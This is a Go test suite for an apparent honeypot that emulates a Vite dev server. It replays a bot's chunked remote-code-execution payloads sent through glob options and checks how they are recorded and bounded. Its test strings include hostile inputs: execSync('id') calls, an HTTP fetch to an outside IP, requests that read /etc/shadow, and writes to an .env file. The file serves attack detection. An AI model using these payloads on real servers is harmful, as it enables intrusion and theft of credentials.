package vite

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
)

const notStatic = "Vite is unable to parse the glob options as the value is not static"

// b64urlRE is the chunk's body in the bot's request: base64url in Buffer.from.
var b64urlRE = regexp.MustCompile(`Buffer\.from\(%22([A-Za-z0-9_-]+)%22,%22base64url%22\)`)

// payloadURI is one of the bot's requests of 2026-12-24 (testdata/payloads-20261224), as received.
func payloadURI(t *testing.T, name string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", "payloads-20261224", name))
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(b))
}

// chunkURI is the bot's request with body in place of its own: the same wrapper runs body with
// Function and gives its value, in base64, as an unknown glob option.
func chunkURI(t *testing.T, body string) string {
	t.Helper()
	return b64urlRE.ReplaceAllLiteralString(payloadURI(t, "1.uri"), "Buffer.from(%22"+base64.RawURLEncoding.EncodeToString([]byte(body))+"%22,%22base64url%22)")
}

// rce is the error message the bot expects for a body that returns v.
func rce(v string) string {
	return `Unknown glob option \"RCE_B64:` + base64.StdEncoding.EncodeToString([]byte(v)) + `\"`
}

// funcBodies are the Function bodies r's payload built at run time.
func funcBodies(r Response) []string {
	var out []string
	for _, c := range r.Calls {
		if c.API == "Function" {
			out = append(out, c.Arg)
		}
	}
	return out
}

// runBody evaluates body as a Function's body in glob options, with the globals g: its value, as
// the key it makes.
func runBody(h *labHost, g *globals, body string) (string, *evaluator, error) {
	ev := &evaluator{h: h, sink: "glob", g: g}
	v, err := ev.evalOptions("{[Function`" + body + "```]: 1}")
	if err != nil {
		return "", ev, err
	}
	keys, _ := enumerate(v)
	return strings.Join(keys, ","), ev, nil
}

// The bot of 2026-12-24 uploads a payload in chunks into globalThis._pc and wants each chunk's ack
// back in Vite's error. The globals persist in State between requests; the last step runs the
// joined chunks; a restart, a crash and an exit empty the globals.
func TestChunkedPayload(t *testing.T) {
	h := newLab(t)
	tok := ""
	for _, name := range []string{"1.uri", "2.uri"} {
		uri := payloadURI(t, name)
		body, err := base64.RawURLEncoding.DecodeString(b64urlRE.FindStringSubmatch(uri)[1])
		if err != nil {
			t.Fatal(err)
		}
		m := regexp.MustCompile(`^globalThis\._pc=\[\];globalThis\._pc\[0\]="([^"]+)";return"C0"$`).FindStringSubmatch(string(body))
		if m == nil {
			t.Fatalf("%s: body %q", name, body)
		}
		if tok == "" {
			tok = m[1]
		}
		var st State
		r := get(h, &st, uri)
		// JavaScript only, no command: the class is exploit (vite.exploit, T1190), not command
		if r.Status != 500 || message(r) != rce("C0") || message(r) != `Unknown glob option \"RCE_B64:QzA=\"` || r.Class != "exploit" {
			t.Errorf("%s: %d %q %s", name, r.Status, message(r), r.Class)
		}
		// the stub holds the suffix twice: both runs record the decoded body, a chunk store
		if fb := funcBodies(r); len(fb) != 2 || fb[0] != string(body) || fb[1] != string(body) || !r.Calls[0].Store || !r.Calls[1].Store {
			t.Errorf("%s: Function calls %q %+v", name, fb, r.Calls)
		}
		if g := st.Globals["_pc"]; g == nil || g.Kind != "array" || len(g.Elem) != 1 || g.Elem[0].Val != m[1] {
			t.Errorf("%s: globals %+v", name, st.Globals)
		}
	}

	var st State
	get(h, &st, payloadURI(t, "1.uri"))
	r := get(h, &st, chunkURI(t, `globalThis._pc[1]="second";return"C1"`))
	if r.Status != 500 || message(r) != rce("C1") || message(r) != `Unknown glob option \"RCE_B64:QzE=\"` {
		t.Errorf("chunk 1: %d %q", r.Status, message(r))
	}
	if g := st.Globals["_pc"]; g == nil || len(g.Elem) != 2 || g.Elem[0].Val != tok || g.Elem[1].Val != "second" {
		t.Errorf("chunk 1: globals %+v", st.Globals)
	}
	// the joined random chunks are not code the reader follows: recorded, then the usual error
	r = get(h, &st, chunkURI(t, `return Function(globalThis._pc.join(""))()`))
	if message(r) != notStatic || !slices.Contains(funcBodies(r), tok+"second") {
		t.Errorf("assembly: %q %q", message(r), funcBodies(r))
	}
	// a line break before ? goes on with the return (no semicolon is inserted there): the ack, as
	// Node answers it, not the array
	r = get(h, &st, chunkURI(t, "globalThis._pc[2] = \"b\"\nreturn globalThis._pc\n  ? \"C\" + (globalThis._pc.length - 1)\n  : \"E\""))
	if message(r) != rce("C2") {
		t.Errorf("? after a line break: %q", message(r))
	}

	// chunks that join into code the reader follows: the last step answers its value
	st = State{}
	get(h, &st, chunkURI(t, `globalThis._pc=[];globalThis._pc[0]="return 'NxV'";return"C0"`))
	get(h, &st, chunkURI(t, `globalThis._pc[1]="+'1248'";return"C1"`))
	r = get(h, &st, chunkURI(t, `return Function(globalThis._pc.join(""))()`))
	if r.Status != 500 || message(r) != rce("NxV1248") || !slices.Contains(funcBodies(r), "return 'NxV'+'1248'") || r.Class != "exploit" {
		t.Errorf("assembly: %d %q %q %s", r.Status, message(r), funcBodies(r), r.Class)
	}
	for _, c := range r.Calls {
		if c.Store {
			t.Errorf("assembly: %q is not a chunk store", c.Arg)
		}
	}
	// new Function is the same constructor
	r = get(h, &st, chunkURI(t, `return new Function(globalThis._pc.join(""))()`))
	if message(r) != rce("NxV1248") || !slices.Contains(funcBodies(r), "return 'NxV'+'1248'") {
		t.Errorf("new Function: %q %q", message(r), funcBodies(r))
	}
	// eval is not followed, but its code is recorded (API eval), and no command ran
	r = get(h, &st, chunkURI(t, `return eval(globalThis._pc.join(""))`))
	if message(r) != notStatic || r.Class != "exploit" || !slices.ContainsFunc(r.Calls, func(c Call) bool { return c.API == "eval" && c.Arg == "return 'NxV'+'1248'" && !c.Store }) {
		t.Errorf("eval: %q %s %+v", message(r), r.Class, r.Calls)
	}

	// the idempotent start of a chunk loader (x = x || []): each chunk keeps the array
	st = State{}
	for i, body := range []string{
		`globalThis._pc = globalThis._pc || []; globalThis._pc[0] = "a"; return "C0"`,
		`globalThis._pc = globalThis._pc || []; globalThis._pc[1] = "b"; return "C1"`,
		`_pc = _pc || []; _pc.push("c"); return "C2"`,
	} {
		if r := get(h, &st, chunkURI(t, body)); message(r) != rce(fmt.Sprintf("C%d", i)) {
			t.Errorf("x = x || [], chunk %d: %q", i, message(r))
		}
	}
	// the stub runs each body twice, so the push runs twice, as in Node
	if g := st.Globals["_pc"]; g == nil || len(g.Elem) != 4 || g.Elem[1].Val != "b" || g.Elem[3].Val != "c" {
		t.Errorf("x = x || []: globals %+v", st.Globals)
	}
	// a minified chunk: a comma sequence, whose value is its last part
	st = State{}
	if r := get(h, &st, chunkURI(t, `return globalThis._pc=[],globalThis._pc[0]="a","C0"`)); message(r) != rce("C0") || st.Globals["_pc"] == nil || len(st.Globals["_pc"].Elem) != 1 {
		t.Errorf("comma sequence: %q %+v", message(r), st.Globals)
	}
	// the value of an assignment is the global's own array: a push through it changes the global
	st = State{}
	if r := get(h, &st, chunkURI(t, `(globalThis._pc ||= []).push("x"); return "C0"`)); message(r) != rce("C0") || st.Globals["_pc"] == nil || len(st.Globals["_pc"].Elem) != 2 {
		t.Errorf("(x ||= []).push: %q %+v", message(r), st.Globals)
	}

	for _, c := range []struct {
		name string
		reqs []string
	}{
		{"exit", []string{chunkURI(t, `process.exit()`)}},
		{"restart", []string{chunkURI(t, `process.getBuiltinModule("fs").appendFileSync("/home/azureuser/merchant-dashboard/.env","#x\n")`)}},
		{"crash", []string{`/@id/__vite-browser-external:x$%7Bimport(%22/etc/shadow%22)%7D`, "/@fs/etc/shadow?raw"}},
	} {
		st := State{}
		get(h, &st, payloadURI(t, "1.uri"))
		if len(st.Globals) != 1 {
			t.Fatalf("%s: globals %+v", c.name, st.Globals)
		}
		var r Response
		for _, u := range c.reqs {
			r = get(h, &st, u)
		}
		if !r.Exit && !r.Restart && !r.Crash || len(st.Globals) != 0 {
			t.Errorf("%s: exit %v restart %v crash %v, globals %+v", c.name, r.Exit, r.Restart, r.Crash, st.Globals)
		}
	}
}

// Assignments in a Function body: to globals (globalThis.x, global.x, globalThis["x"], a bare name),
// += on strings and numbers, ||=, &&= and ??=, push and element writes on a stored array, keys of a
// stored object, and statements a line break ends. The globals persist from one body to the next.
func TestGlobalStatements(t *testing.T) {
	h := newLab(t)
	g := newGlobals(&State{}, MaxGlobalCost)
	for _, c := range []struct{ body, want string }{
		{`globalThis._p = "a"; globalThis._p += "b"; return globalThis._p`, "ab"},
		{`globalThis._p += "c"; return _p`, "abc"}, // a bare name reads the global
		{`globalThis._u += "x"; return _u`, "undefinedx"},
		{`globalThis.n = 1; globalThis.n += 2; return n + 1`, "4"},
		{`_q = "v"; return globalThis._q + _q`, "vv"}, // sloppy mode: a bare name's write makes a global
		{`global._g = "w"; return globalThis._g + global._g`, "ww"},
		{`globalThis["_k"] = 5; return _k`, "5"},
		{`globalThis[1 + 1] = "two"; return globalThis["2"] + globalThis["nope"]`, "twoundefined"},
		{`return globalThis._v = "z"`, "z"}, // an assignment's value is the value assigned
		{`var a = _w = 7; return a + _w`, "14"},
		{`var l = 1; l += 1; l = l + "!"; return l`, "2!"},
		{`globalThis.a = []; globalThis.a.push("x", "y"); return globalThis.a.push("z") + ":" + a.join("-") + ":" + a.length + ":" + a[1]`, "3:x-y-z:3:y"},
		{`globalThis.a[4] = "e"; return a.join() + "|" + a[3] + "|" + a["length"]`, "x,y,z,,e|undefined|5"},
		{`var p = a; p.push("f"); p[0] = "X"; return a.join("") + p.length`, "Xyzef6"}, // a local alias is the same array
		{`globalThis.a[1] += "!"; return a[1]`, "y!"},
		{`globalThis.o = {k: 1}; o.l = "2"; globalThis.o["m"] = null; return JSON.stringify(globalThis.o)`, `{"k":1,"l":"2","m":null}`},
		{`globalThis._z ||= []; _z.push(1); globalThis._z ||= "no"; globalThis._y ??= "d"; _y &&= _y + "e"; return _z.length + _y`, "1de"},
		{"globalThis._s = 'a'\nglobalThis._s += 'b'\nreturn _s", "ab"}, // a line break ends a statement
		{"return\n'x'", "undefined"},
		{`globalThis.e = process.env; return e.HOME`, "/home/azureuser"}, // a copy: shortcut, see storable
		// a global takes its own array or object again: x = x || [] keeps it
		{`globalThis._pc = globalThis._pc || []; globalThis._pc[0] = "a"; return _pc.length`, "1"},
		{`globalThis._pc = globalThis._pc || []; globalThis._pc[1] = "b"; return _pc.join()`, "a,b"},
		{`_pc = _pc || []; var p = _pc; _pc = p; globalThis.o = o; return _pc.length + JSON.stringify(o)`, `2{"k":1,"l":"2","m":null}`},
		// the value of an assignment is the global's own array or object
		{`(globalThis._q2 ||= []).push("x"); return _q2.join()`, "x"},
		{`return (globalThis._q3 = []).push("x") + _q3.join()`, "1x"},
		{`var p = (_q4 = {}); p.k = 1; return JSON.stringify(_q4)`, `{"k":1}`},
		// comma sequences: each part runs, the value is the last
		{`return globalThis._s3 = [], globalThis._s3[0] = "a", "C0"`, "C0"},
		{`return _s3.join() + (1, 2)`, "a2"},
		{`_a3 = 1, _b3 = 2; return _a3 + _b3`, "3"},
		{`var v1 = 1, v2 = 2, v3; return v1 + v2 + typeof v3`, "3undefined"},
		// ||=, &&= and ??= that write nothing do not run their right side
		{`globalThis._once = 1; _once ||= process.getBuiltinModule("child_process").execSync("id"); return _once`, "1"},
		{`_pc ??= new Array(); _n = null; _n &&= eval("x"); return _pc.length + "" + _n`, "2null"},
		{"_once ||= f(\n1)\nglobalThis._after = 2; return _after", "2"},
		{"_once ||= a\n+ b; return _once", "1"},
		{"globalThis._t = 'a'\n'b'\nreturn _t", "a"}, // a string after a line break starts a statement
		// new Function is Function; delete removes a global; an array body is String(arr), as in Node
		{`globalThis._pc2 = ["return 'NxV'", "+'1'"]; return new Function(_pc2.join(""))()`, "NxV1"},
		{`var c = _pc2.join(""); delete globalThis._pc2; return Function(c)() + typeof globalThis._pc2`, "NxV1undefined"},
		{`globalThis._d = "x"; _e = "y"; var r = delete _d; delete global["_e"]; return r + typeof globalThis._d + typeof globalThis._e`, "trueundefinedundefined"},
		{`return delete globalThis._nope`, "true"},
		{`return Function(["return 1", "+2"])()`, "2"},
		// an operator after a line break goes on with the statement, as in Node (_pc is ["a", "b"])
		{"return globalThis._pc\n  ? \"C\" + (globalThis._pc.length - 1)\n  : \"E\"", "C1"},
		{"return _pc.length\n=== 1", "false"},
		{"return \"C0\"\n? \"x\" : \"y\"", "x"},
		{"_a4 = 1\n=== 2; return _a4", "false"},
	} {
		if got, _, err := runBody(h, g, c.body); err != nil || got != c.want {
			t.Errorf("%s: %q %v, want %q", c.body, got, err, c.want)
		}
	}
	for _, body := range []string{
		`globalThis.f = Buffer.from`,         // a function
		`globalThis.f = Buffer.from("a")`,    // a Buffer
		`globalThis.f = {a: {b: 1}}`,         // an object in an object
		`globalThis.f = [[1]]`,               // an array in an array
		`globalThis.f = process`,             // a host object
		`globalThis.f = a`,                   // an array another global holds
		`globalThis.f = {__proto__: {a: 1}}`, // a prototype
		`process = 1`, `globalThis.Buffer = 1`, `globalThis.toString = 1`, `globalThis = 1`, `global["process"] = 1`,
		`globalThis.o.k.j = 1`, `globalThis.a.length = 0`, `globalThis.a.x = 1`,
		`var l = []; l.push(1)`, `var l = []; l[0] = 1`, // a local array is a copy here
		`nope[0] = 1`, `nope += 1`, `globalThis.nope[0] = 1`, `globalThis._v -= 1`,
		`globalThis.c = "1"; return eval(globalThis.c)`, // eval stays unsupported
		`return process["env"]`, `return globalThis["process"]`, `return a["join"]("")`, `return "ab"[0]`,
		`var l = "a"` + strings.Repeat("; l += l", 21), // 2 MiB: past the bound of a string
		// code Node rejects: what follows a value, and keywords as targets
		`return "C0" "x"`, `_x = 1 2`, `var a1 = 1 2`, `var if = 1`, `this = 1; return "C0"`, `typeof = 1; return "C0"`,
		`new.target = 1`, `globalThis.this = 1; return this`,
		// an operator the reader does not know after a line break goes on with the statement
		"return _pc.length\n< 1", "_a4 = 1\nin x",
		// delete of what is not a global property, new of what is not Function
		`var l = 1; delete l`, `delete process`, `delete globalThis.a[0]`, `delete globalThis`, `delete globalThis.o.k`,
		`delete this.x`, `return new Array()`, `return new Function`,
	} {
		if got, _, err := runBody(h, g, body); err == nil {
			t.Errorf("%s: %q, want an error", body, got)
		}
	}
	// this is the receiver: not followed, not a ReferenceError
	if _, _, err := runBody(h, g, `this._t = 1; return "C0"`); err == nil || !err.(*jsErr).unsupported {
		t.Errorf("this._t: %v", err)
	}
	if f := g.st.Globals["f"]; f != nil {
		t.Errorf("stored %+v", f)
	}
	if n := GlobalBytes(*g.st); n != g.bytes {
		t.Errorf("bytes %d, counted %d", n, g.bytes)
	}
	if n := GlobalCost(*g.st); n != g.cost {
		t.Errorf("cost %d, counted %d", n, g.cost)
	}
	// a right side that does not run records no call
	if _, ev, err := runBody(h, g, `_once ||= process.getBuiltinModule("child_process").execSync("id")`); err != nil || len(ev.calls) != 0 {
		t.Errorf("||= that writes nothing: %v %+v", err, ev.calls)
	}
	// code built at run time is recorded where the reader does not follow it further: eval's code,
	// and a body that is an array with one element (not a template's strings)
	code := "require('http').get('http://203.0.113.7/x')"
	if _, ev, err := runBody(h, g, `return eval("`+code+`")`); err == nil || !err.(*jsErr).unsupported || len(ev.calls) != 1 || ev.calls[0].API != "eval" || ev.calls[0].Arg != code {
		t.Errorf("eval: %v %+v", err, ev.calls)
	}
	if got, ev, err := runBody(h, g, `globalThis._one = ["return 'http://203.0.113.7/x'"]; return Function(globalThis._one)()`); err != nil || got != "http://203.0.113.7/x" ||
		len(ev.calls) != 1 || ev.calls[0].API != "Function" || ev.calls[0].Arg != "return 'http://203.0.113.7/x'" || ev.calls[0].Store {
		t.Errorf("an array body: %q %v %+v", got, err, ev.calls)
	}
	// a body that runs itself: the bound on Function bodies ends it
	if _, ev, err := runBody(h, g, `globalThis.r = "return Function(globalThis.r)()"; return Function(r)()`); err == nil || ev.funcs != maxFuncs || len(ev.calls) != maxFuncs {
		t.Errorf("recursion: %v, %d bodies, %d calls", err, ev.funcs, len(ev.calls))
	}
	// Function bodies have their own bound: a decoded body runs maxCalls commands
	cmds := "var c = process.getBuiltinModule('child_process');" + strings.Repeat(" c.execSync('id');", maxCalls) + " return 'ok'"
	if got, ev, err := runBody(h, g, `return Function(atob("`+base64.StdEncoding.EncodeToString([]byte(cmds))+`"))()`); err != nil || got != "ok" || len(ev.calls) != maxCalls+1 {
		t.Errorf("commands in a Function body: %q %v, %d calls", got, err, len(ev.calls))
	}
}

// Statements and assignments are steps: a long chain, and a body that runs many times, end at
// maxSteps (unsupported, "too long") and do not run without bound.
func TestStatementSteps(t *testing.T) {
	h := newLab(t)
	for name, body := range map[string]string{
		"chain":      strings.Repeat("_c=", 32000) + "1",
		"local":      "var l; " + strings.Repeat("l=", 32000) + "1",
		"called":     `var c = "l="` + strings.Repeat("; c += c", 14) + `; var f = Function("var l;" + c + "1")` + strings.Repeat("; f()", 700) + `; return "C0"`,
		"statements": `var c = ";"` + strings.Repeat("; c += c", 15) + `; var f = Function(c)` + strings.Repeat("; f()", 100) + `; return "C0"`,
		"var":        `var c = "var l;"` + strings.Repeat("; c += c", 12) + `; var f = Function(c)` + strings.Repeat("; f()", 100) + `; return "C0"`,
		// each name of one var statement, and each token a ||= skips
		"names": `var d = ",a"` + strings.Repeat("; d += d", 12) + `; var f = Function("var a" + d)` + strings.Repeat("; f()", 100) + `; return "C0"`,
		"skip":  `var e = "+1"` + strings.Repeat("; e += e", 12) + `; var f = Function("var o = 1; o ||= 1" + e)` + strings.Repeat("; f()", 100) + `; return "C0"`,
	} {
		g := newGlobals(&State{}, MaxGlobalCost)
		_, ev, err := runBody(h, g, body)
		if err == nil || err.Error() != "too long" || ev.steps > maxSteps+1 || len(g.st.Globals) != 0 {
			t.Errorf("%s: %v, %d steps, globals %+v", name, err, ev.steps, g.st.Globals)
		}
	}
	// a string method's work is steps too, and its result has the bound of a string: a body that
	// runs one on a big string many times, or doubles a string with it, ends
	for name, body := range map[string]string{
		"concat":     `var s = "a"` + strings.Repeat("; s = s.concat(s)", 21),
		"replaceAll": `var s = "a"` + strings.Repeat(`; s = s.replaceAll("a", "aa")`, 21),
		"template":   `var s = "a"` + strings.Repeat("; s = \\`\\${s}\\${s}\\`", 21), // escaped in runBody's template
		"split":      `var s = "a"` + strings.Repeat("; s += s", 16) + strings.Repeat(`; s.split("")`, 20),
		"split cap":  `var s = "a"` + strings.Repeat("; s += s", 17) + `; s.split("")`,
		"upper":      `var s = "a"` + strings.Repeat("; s += s", 20) + strings.Repeat("; s.toUpperCase()", 10),
	} {
		if _, _, err := runBody(h, newGlobals(&State{}, MaxGlobalCost), body+`; return "C0"`); err == nil || err.Error() != "too long" {
			t.Errorf("%s: %v", name, err)
		}
	}
	// the bounds leave room for a real assembly: split and join a 256 KiB payload
	body := `var s = "abcdefg,"` + strings.Repeat("; s += s", 15) + `; return s.split(",").join(";").length`
	if got, _, err := runBody(h, newGlobals(&State{}, MaxGlobalCost), body); err != nil || got != "262144" {
		t.Errorf("split and join: %q %v", got, err)
	}
}

// storeOnly: a body that only stores literals in globals (a chunk of an upload); anything that
// runs code or reads other data is not one.
func TestStoreOnly(t *testing.T) {
	for body, want := range map[string]bool{
		`globalThis._pc=[];globalThis._pc[0]="tok";return"C0"`:                 true,
		`globalThis._pc[1]="mple.com/x.js')";return"C1"`:                       true,
		`globalThis._pc = globalThis._pc || []; globalThis._pc.push("a", "b")`: true,
		"_p += `chunk`\nglobal._o = {}\nglobalThis['k'][0] ??= 1":              true,
		`globalThis._pc=[];return"C0"; foo()`:                                  false, // code after the return
		`return "C0"`:                                                          false, // no store
		`globalThis._pc[0]=atob("eA==")`:                                       false,
		`globalThis._pc[0]="a"+"b"`:                                            false,
		`var l=1;globalThis._pc[0]="a"`:                                        false,
		`globalThis._pc[i]="a"`:                                                false,
		`globalThis._pc.push(x)`:                                               false,
		`process.env.X="a"`:                                                    false,
		`globalThis="a"`:                                                       false,
		`globalThis._pc[0]="a";return Function(_pc.join(""))()`:                false,
		`globalThis._x=globalThis._y`:                                          false,
	} {
		toks, _ := tokens(u16(body))
		if got := storeOnly(toks); got != want {
			t.Errorf("%s: %v, want %v", body, got, want)
		}
	}
}

// The bounds: a session's bytes, names and elements, and the caller's cap across sessions. Past
// one, the write is unsupported (the "not static" error) and nothing is cut short.
func TestGlobalBounds(t *testing.T) {
	h := newLab(t)
	g := newGlobals(&State{}, MaxGlobalCost)
	part := strings.Repeat("a", 8<<10)
	runBody(h, g, `globalThis.s = ""`)
	n := 0
	for ; n < 40; n++ {
		if _, _, err := runBody(h, g, `globalThis.s += "`+part+`"`); err != nil {
			break
		}
	}
	if s := g.st.Globals["s"]; n != 31 || len(s.Val) != 31*len(part) || g.bytes > MaxGlobalBytes || GlobalBytes(*g.st) != g.bytes {
		t.Errorf("bytes: %d parts, %d bytes", n, g.bytes)
	}

	g = newGlobals(&State{}, MaxGlobalCost)
	for i := range maxGlobalNames + 1 {
		_, _, err := runBody(h, g, fmt.Sprintf("globalThis.n%d = 1", i))
		if (err != nil) != (i == maxGlobalNames) {
			t.Errorf("name %d: %v", i, err)
		}
	}
	if _, _, err := runBody(h, g, "globalThis.n0 = 2"); err != nil { // an old name takes no new room
		t.Errorf("old name: %v", err)
	}

	g = newGlobals(&State{}, MaxGlobalCost)
	for _, c := range []struct {
		body string
		ok   bool
	}{
		{`globalThis.a = []; globalThis.a[4095] = 1; return a.length`, true}, {`globalThis.a.push(1)`, false},
		{`globalThis.b = [1]`, false}, {`globalThis.b = "x"`, true}, {`globalThis.a[0] = "x"`, true},
		{`globalThis.o = {}`, true}, {`globalThis.o.k = 1`, false},
	} {
		if _, _, err := runBody(h, g, c.body); (err == nil) != c.ok {
			t.Errorf("%s: %v", c.body, err)
		}
	}
	if g := newGlobals(&State{}, MaxGlobalCost); true {
		if _, _, err := runBody(h, g, `globalThis.c = []; globalThis.c[4096] = 1`); err == nil {
			t.Error("an index past the element bound")
		}
	}
	// the copies of one request: a write then a read of a big array copies it again
	for body, ok := range map[string]bool{strings.Repeat("a.length;", 40): true, strings.Repeat("a[0] = 1; a.length;", 40): false} {
		g := newGlobals(&State{}, MaxGlobalCost)
		runBody(h, g, `globalThis.a = []; a[4095] = 0`)
		g.work = 0 // a new request
		if _, _, err := runBody(h, g, body); (err == nil) != ok {
			t.Errorf("copies: %.40s: %v", body, err)
		}
	}
	// a join past the bound of a string
	g = newGlobals(&State{}, MaxGlobalCost)
	for sep, ok := range map[string]bool{strings.Repeat("s", 200): true, strings.Repeat("s", 300): false} {
		if _, _, err := runBody(h, g, `globalThis.a = []; a[4095] = 0; return a.join("`+sep+`").length`); (err == nil) != ok {
			t.Errorf("join with %d: %v", len(sep), err)
		}
	}

	// the caller's budget across sessions: none left, too little, enough
	for cap, ok := range map[int]bool{-1: false, 100: false, 4096: true} {
		r := Serve(h, Request{Method: "GET", URL: payloadURI(t, "1.uri"), Config: Config{Root: h.root}, GlobalCap: cap})
		want := notStatic
		if ok {
			want = rce("C0")
		}
		if r.Status != 500 || message(r) != want || GlobalCost(r.State) > max(cap, 0) {
			t.Errorf("cap %d: %d %q, cost %d", cap, r.Status, message(r), GlobalCost(r.State))
		}
	}
	// the cap counts the memory of each element, not only the bytes: 4096 empty elements are 1
	// byte of data, but about 512 KiB in core's copy of the State
	g = newGlobals(&State{}, MaxGlobalCost)
	runBody(h, g, `globalThis.a = []; a[4095] = null`)
	if b, c := GlobalBytes(*g.st), GlobalCost(*g.st); b != 1 || c < 4096*globalOverhead || c != g.cost {
		t.Errorf("4096 nulls: %d bytes, cost %d (counted %d)", b, c, g.cost)
	}
	for cap, ok := range map[int]bool{100 << 10: false, MaxGlobalCost: true} {
		r := Serve(h, Request{Method: "GET", URL: chunkURI(t, `globalThis.a = []; a[4095] = null; return "C0"`), Config: Config{Root: h.root}, GlobalCap: cap})
		want := notStatic
		if ok {
			want = rce("C0")
		}
		if message(r) != want || GlobalCost(r.State) > cap {
			t.Errorf("4096 nulls, cap %d: %q, cost %d", cap, message(r), GlobalCost(r.State))
		}
	}

	// the State goes to the sandbox and back as JSON: numbers JSON cannot write survive
	g = newGlobals(&State{}, MaxGlobalCost)
	if _, _, err := runBody(h, g, `globalThis.u = [NaN, Infinity, -Infinity, -0, 1e21, 0.1, true, false, null, undefined, "s"]; globalThis.o = {b: 1, 2: "x", a: "y"}`); err != nil {
		t.Fatal(err)
	}
	b, err := json.Marshal(*g.st)
	if err != nil {
		t.Fatal(err)
	}
	var back State
	if err := json.Unmarshal(b, &back); err != nil {
		t.Fatal(err)
	}
	got, _, err := runBody(h, newGlobals(&back, MaxGlobalCost), `return u.join() + "|" + (1 / u[3]) + "|" + Object.keys(o).join()`)
	if want := "NaN,Infinity,-Infinity,0,1e+21,0.1,true,false,,,s|-Infinity|2,b,a"; err != nil || got != want {
		t.Errorf("JSON: %q %v, want %q", got, err, want)
	}

	// a Function body keeps up to MaxGlobalBytes, all an upload can be (an IOC past 16 KiB reaches
	// core); past that Arg is cut and the hash is the whole body's
	g = newGlobals(&State{}, MaxGlobalCost)
	half := strings.Repeat("b", 9000)
	runBody(h, g, `globalThis.big = "`+half+`"; globalThis.big += "`+half+`"`)
	_, ev, err := runBody(h, g, `return Function("return 1//" + big)()`)
	if full := "return 1//" + half + half; err != nil || len(ev.calls) != 1 || ev.calls[0].Arg != full || ev.calls[0].Sum != "" {
		t.Errorf("18 KB body: %v %d calls", err, len(ev.calls))
	}
	g = newGlobals(&State{}, MaxGlobalCost)
	_, ev, err = runBody(h, g, `var b = "`+half+`"`+strings.Repeat("; b += b", 5)+`; Function(b); Function(b + 1); Function(b + 2); return 1`)
	full := strings.Repeat(half, 32)
	sum := sha256.Sum256([]byte(full))
	if err != nil || len(ev.calls) != 3 || ev.calls[0].Arg != full[:MaxGlobalBytes] || ev.calls[0].Sum != hex.EncodeToString(sum[:]) {
		t.Errorf("288 KB body: %v %d calls", err, len(ev.calls))
	}
	// the Function bodies of one request keep maxFuncArgs together: the third keeps only its hash
	if len(ev.calls) == 3 && (len(ev.calls[1].Arg) != MaxGlobalBytes || ev.calls[2].Arg != "" || ev.calls[2].Sum == "" || g.args != maxFuncArgs) {
		t.Errorf("request bound: %d %d bytes, %d kept", len(ev.calls[1].Arg), len(ev.calls[2].Arg), g.args)
	}
}
